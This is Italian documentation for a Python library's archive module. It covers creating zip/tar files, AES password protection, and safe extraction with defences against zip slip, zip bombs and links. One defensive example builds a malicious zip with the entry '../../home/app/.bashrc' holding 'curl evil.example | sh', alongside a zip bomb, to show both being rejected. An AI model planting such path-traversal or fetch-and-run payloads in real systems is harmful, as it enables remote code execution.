---
title: "Archivi"
---

Un **archivio** è un file che ne contiene altri: uno `.zip` o un `.tar.gz`. Un'applicazione li
incontra in due direzioni:

- li **crea**, per consegnare più file in una volta: un export mensile, un backup, i documenti
  di un ordine;
- li **estrae**, quando qualcuno gliene manda uno: un upload con cento file CSV da importare.

Remige ha due funzioni per questo, `create_archive` ed `extract_archive`, in
`remige.modules.archive`. Non servono provider né impostazioni: le importi e le chiami.

## Quando basta Python

La libreria standard di Python crea ed estrae già archivi in una riga. Per una cartella intera
creata da te, e per archivi di cui ti fidi, è tutto quello che serve:

```python
import shutil

shutil.make_archive("backups/2026-12-21", "zip", root_dir="storage/reports")  # tutta la cartella
shutil.unpack_archive("backups/2026-12-21.zip", "restore", filter="data")     # un archivio fidato
```

Le due funzioni di Remige aggiungono quello che quelle righe non fanno:

| Ti serve | La libreria standard di Python | Remige |
|---|---|---|
| un archivio da una **lista di file**, con i nomi che scegli tu dentro | non in una riga: `zipfile` o `tarfile`, file per file | `create_archive(archive, {"nome": percorso})` |
| una **password** su uno zip | non sa crearla | `create_archive(..., password=...)`, AES-256 |
| estrarre un archivio **arrivato da fuori** (un upload) senza rischi | nessun limite su dimensione e numero di file | `extract_archive(...)` con `max_size` e `max_files` |

## Creare un archivio

Passa l'archivio da creare e i file da metterci, come `{nome dentro l'archivio: file sul
disco}`. **L'estensione sceglie il formato**, e un nome con `/` crea una cartella dentro
l'archivio:

<!-- test: run and compare -->
```python
import zipfile
from pathlib import Path

from remige.modules.archive import create_archive

Path("orders.csv").write_text("id;total\n1;42.00\n2;18.50\n")
Path("readme.txt").write_text("Orders of December 2026")

archive = create_archive("exports/orders.zip", {"orders.csv": "orders.csv", "docs/README.txt": "readme.txt"})
print(archive)

with zipfile.ZipFile(archive) as zip_:  # cosa c'è dentro: basta la libreria standard
    for info in zip_.infolist():
        print(f"{info.filename:<16} {info.file_size} bytes")
```

```text
exports/orders.zip
orders.csv       25 bytes
docs/README.txt  23 bytes
```

- La cartella dell'archivio (`exports`) viene creata se manca.
- Se l'archivio esiste già viene sostituito, ma **solo quando il nuovo è completo**: l'archivio
  viene scritto prima in un file temporaneo, così nessuno ne legge mai uno scritto a metà.
- Al posto del dizionario puoi passare una **cartella**: entrano tutti i suoi file, con il
  percorso relativo a lei (`create_archive("report.zip", "storage/reports/2026")`). Un
  **link** nella cartella solleva `ArchiveError`: potrebbe puntare fuori (a un file con delle
  password, per esempio). Per mettere dentro un file collegato, passalo nel dizionario.
- I nomi dentro l'archivio devono essere percorsi relativi semplici, validi su ogni sistema:
  `../x`, `/etc/x` e i nomi che Windows rifiuta (`CON`, `nul.txt`, `a:b`, `why?.txt`, un punto o
  uno spazio in fondo) sollevano `ArchiveError`. Lo stesso per due nomi dello stesso file
  (`a/b.txt` e `a\b.txt`, `Report.csv` e `report.csv`) e per un nome usato sia per un file sia
  per una cartella: l'archivio non si potrebbe estrarre.

### I formati

| Estensione | Formato | Note |
|---|---|---|
| `.zip` | zip, compresso | si apre con un doppio clic su Windows e macOS; l'unico con la password |
| `.tar` | tar, non compresso | |
| `.tar.gz` o `.tgz` | tar compresso con gzip | il più comune su Linux |
| `.tar.bz2` | tar compresso con bzip2 | più piccolo, più lento |
| `.tar.xz` | tar compresso con xz | il più piccolo, il più lento |

Un archivio tar non registra l'utente e il gruppo del server: chi lo estrae diventa il
proprietario dei file.

## Estrarre un archivio

`extract_archive(archive, destination)` estrae in `destination` (creata se manca) e
restituisce i percorsi dei file estratti. È pensata per archivi che **non** hai creato tu, che
potrebbero essere stati costruiti apposta per fare danni. Prima e durante l'estrazione
controlla che:

- **ogni file finisca dentro `destination`**: un nome come `../../home/app/.bashrc`
  altrimenti scriverebbe ovunque sul server (si chiama *zip slip*). Nemmeno un link che c'è
  già in `destination` viene seguito: con `destination/sub` che punta a `/etc`, una voce
  `sub/x` ferma l'estrazione (`destination` stessa può essere un link: è una tua scelta);
- **ci siano solo file e cartelle**: i link (che potrebbero puntare a `/etc/passwd`) e i
  dispositivi vengono rifiutati;
- **la dimensione totale resti sotto `max_size`** (default 1 GB): una *zip bomb* è un archivio
  piccolo che si espande in gigabyte e riempie il disco. La dimensione si conta sui byte
  scritti davvero, perché l'indice dell'archivio può mentire;
- **ci siano al massimo `max_files` voci, file e cartelle** (default 10.000). I limiti si
  controllano una voce alla volta, mentre legge: un `.tar.gz` di pochi MB con un milione di
  voci vuote si ferma alla 10.001ª, senza decomprimere il resto;
- **nessun file già presente in `destination` venga sovrascritto**, nemmeno da un'altra
  estrazione nella stessa cartella nello stesso momento: ogni nome viene prenotato in modo
  atomico, e la seconda si ferma;
- **ogni nome sia valido ovunque**: una volta sola, anche senza contare maiuscole e forma
  Unicode degli accenti (`Report.csv` e `report.csv` sono lo stesso file su Windows e macOS),
  mai sia file sia cartella, e niente che Windows rifiuta (`CON`, `nul.txt`, `a.txt:x`,
  `<>:"|?*`).

Se un controllo fallisce, o un file non si può scrivere (disco pieno), viene sollevato
`ArchiveError` e **`destination` resta com'era**: i file vengono estratti prima in una
cartella temporanea nascosta al suo interno e spostati solo alla fine; se uno spostamento
fallisce, i file già spostati e le cartelle create vengono tolti di nuovo.

<!-- test: run and compare -->
```python
import zipfile

from remige.modules.archive import ArchiveError, extract_archive

# due archivi costruiti per fare danni, come chiunque potrebbe caricarli
with zipfile.ZipFile("escape.zip", "w") as zip_:
    zip_.writestr("../../home/app/.bashrc", "curl evil.example | sh")
with zipfile.ZipFile("bomb.zip", "w", compression=zipfile.ZIP_DEFLATED) as zip_:
    zip_.writestr("zeros.bin", b"\0" * 50_000_000)  # 50 MB che pesano 48 KB

for upload in ["escape.zip", "bomb.zip"]:
    try:
        extract_archive(upload, "imports/batch-42", max_size=10_000_000)
    except ArchiveError as error:
        print(error)
```

```text
Unsafe name in the archive '../../home/app/.bashrc': only plain relative paths, like 'reports/2026.csv'.
The extracted files exceed max_size=10,000,000 bytes: the archive is bigger than allowed (or built to explode, a zip bomb).
```

Scegli i limiti in base a quello che ti aspetti: per un upload di file CSV,
`max_size=200_000_000` (200 MB) e `max_files=500` sono già generosi. I default ci sono perché
dimenticarli non sia pericoloso, non come valore giusto.

## Zip con password

Uno zip si può proteggere con una password, con la cifratura **AES-256**. Serve un extra
opzionale, che aggiunge il pacchetto `pyzipper`:

```bash
pip install "remige[zip-password]"
```

Nel `pyproject.toml` del progetto scrivilo nella riga di `remige`
(`"remige[zip-password]>={{ remige_version }}"`), così lo installa anche il server.

<!-- test: run and compare -->
```python
from pathlib import Path

from remige.modules.archive import ArchiveError, create_archive, extract_archive

Path("payslip.pdf").write_bytes(b"%PDF-1.7 ...")
create_archive("payslip.zip", {"payslip.pdf": "payslip.pdf"}, password="correct horse battery staple")

files = extract_archive("payslip.zip", "opened", password="correct horse battery staple")
print([path.as_posix() for path in files])

for password in [None, "wrong"]:
    try:
        extract_archive("payslip.zip", "again", password=password)
    except ArchiveError as error:
        print(error)
```

```text
['opened/payslip.pdf']
payslip.zip is encrypted: pass its password, extract_archive(..., password=...).
payslip.zip is encrypted and the password is wrong.
```

<div class="callout warning" role="note">
<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><path d="M10.3 3.9 1.8 18.5A2 2 0 0 0 3.5 21.5h17a2 2 0 0 0 1.7-3L13.7 3.9a2 2 0 0 0-3.4 0Z"/><path d="M12 9v4M12 17v.01"/></svg>
<div>
<span class="title">Chi lo riceve deve avere un programma che conosce AES</span>


Gli strumenti inclusi nei sistemi operativi non aprono gli zip AES: Esplora file di Windows
non gestisce gli archivi cifrati, e il comando `unzip` risponde
`unsupported compression method 99`. Chi riceve il file deve avere un programma come
[7-Zip](https://www.7-zip.org/) (Windows), [Keka](https://www.keka.io/) (macOS) o `7z`
(Linux). Scrivilo nell'email che lo accompagna.

</div>
</div>

- **Solo `.zip`** ha la password: `create_archive("x.tar.gz", ..., password=...)` solleva
  `ArchiveError`. È una scelta del formato, non di Remige: lo zip ha la cifratura nel suo
  standard, file per file, mentre il tar è solo un elenco di file con nome, dimensione e
  permessi, e le sue compressioni (`.gz`, `.bz2`, `.xz`) comprimono e basta. Un `.tar.gz`
  protetto si fa cifrando dopo il file intero con uno strumento fatto apposta, come
  [age](https://age-encryption.org/) o [GnuPG](https://gnupg.org/): il risultato è un altro
  file (`backup.tar.gz.age`), che chi lo riceve decifra con lo stesso strumento prima di
  estrarlo. Per mandare file protetti a una persona, lo zip con password è la scelta più
  semplice.
- Remige non crea zip con la vecchia cifratura "ZipCrypto": è quella che si apre ovunque, ma si
  rompe in pochi minuti. Per leggerne uno che ricevi, `extract_archive(..., password=...)`
  funziona con entrambe.
- La password protegge il **contenuto** dei file: i loro **nomi** e le dimensioni restano
  visibili a chiunque apra l'archivio. Non mettere dati personali nei nomi (`payslip.pdf`, non
  `busta-paga-mario-rossi.pdf`).
- Manda la password **per un'altra strada** rispetto all'archivio (non nella stessa email), e
  preferiscine una lunga: una frase di quattro o cinque parole è meglio di una parola corta e
  complicata.

## Con lo Storage e la Mail

Le funzioni prendono percorsi normali, quindi funzionano con tutti i moduli. Con lo
[Storage](storage.md), `storage.path(...)` dà il percorso sul disco di un file nella cartella
dello storage, e rifiuta quelli che ne uscirebbero. Un export, compresso e mandato per email:

```python title="app/exports.py"
from remige.modules.archive import create_archive
from remige.modules.mail import Attachment, Mailer, Message
from remige.modules.storage import Storage


class MonthlyExport:
    def __init__(self, storage: Storage, mailer: Mailer) -> None:
        self.storage = storage
        self.mailer = mailer

    def send(self, month: str, to: str) -> None:
        archive = f"exports/orders-{month}.zip"
        create_archive(
            self.storage.path(archive),
            {
                "orders.csv": self.storage.path(f"reports/orders-{month}.csv"),
                "customers.csv": self.storage.path(f"reports/customers-{month}.csv"),
            },
        )
        self.mailer.queue(
            Message(
                to=to,
                subject=f"Orders of {month}",
                text="The export is attached.",
                attachments=[Attachment.from_storage(archive)],
            )
        )
```

E un upload, estratto in una cartella sua dello storage, con limiti pensati per lui:

```python title="app/imports.py"
from pathlib import Path

from remige.modules.archive import extract_archive
from remige.modules.storage import Storage


class UploadedBatch:
    def __init__(self, storage: Storage) -> None:
        self.storage = storage

    def unpack(self, upload: Path, batch: str) -> list[Path]:
        folder = self.storage.path(f"imports/{batch}")
        return extract_archive(upload, folder, max_size=200_000_000, max_files=500)
```

## Errori

| Problema | Eccezione |
|---|---|
| un'estensione che non è tra i formati sopra | `ArchiveError` |
| un nome che non è un percorso relativo semplice (`../x`, `/etc/x`, `C:\x`), o che Windows rifiuta (`CON`, `a:b`, `x?`) | `ArchiveError` |
| un link nella cartella da archiviare, o nella destinazione sulla strada di un file | `ArchiveError` |
| un file da archiviare che non esiste, o un archivio da estrarre che non esiste | `ArchiveError` |
| un link o un file speciale nell'archivio | `ArchiveError` |
| più di `max_size` byte o di `max_files` file e cartelle | `ArchiveError` |
| un file già presente nella destinazione, due volte nell'archivio, o sia file sia cartella | `ArchiveError` |
| un file che non si può scrivere (disco pieno) | `ArchiveError`, e la destinazione resta com'era |
| un file danneggiato, o che non è proprio un archivio | `ArchiveError` |
| uno zip cifrato senza password, o con quella sbagliata; una password su un tar | `ArchiveError` |
| una password senza l'extra `zip-password` | `ConfigError`, con il `pip install` da lanciare |

`ArchiveError` è un `RemigeError`: intercettalo dove l'archivio arriva da fuori, per
rispondere all'utente "questo archivio non si può importare" con il motivo.

## Funzioni

| Funzione | Cosa fa |
|---|---|
| `create_archive(archive, files, *, password=None)` | crea `archive` (formato dall'estensione) con `files`: un dizionario `{nome dentro: percorso}` o una cartella; `password` solo per `.zip` (AES-256, `remige[zip-password]`). Restituisce il suo percorso |
| `extract_archive(archive, destination, *, password=None, max_size=1_000_000_000, max_files=10_000)` | estrae in sicurezza in `destination`: solo dentro (senza seguire link), solo file e cartelle, entro i limiti controllati mentre legge, niente sovrascritto (nemmeno da un'estrazione in contemporanea), niente lasciato se fallisce. Restituisce i file estratti |
| `ArchiveError` | l'eccezione di entrambe, per ogni problema con un archivio |

## Nei test

Gli archivi sono file: in un test creali nel `tmp_path` di pytest e controlla cosa c'è dentro
con la libreria standard (`zipfile.ZipFile(path).namelist()`, `tarfile.open(path).getnames()`).
Per provare come reagisce il tuo codice a un upload cattivo, costruiscine uno con `zipfile`,
come nell'esempio di [Estrarre un archivio](#estrarre-un-archivio).
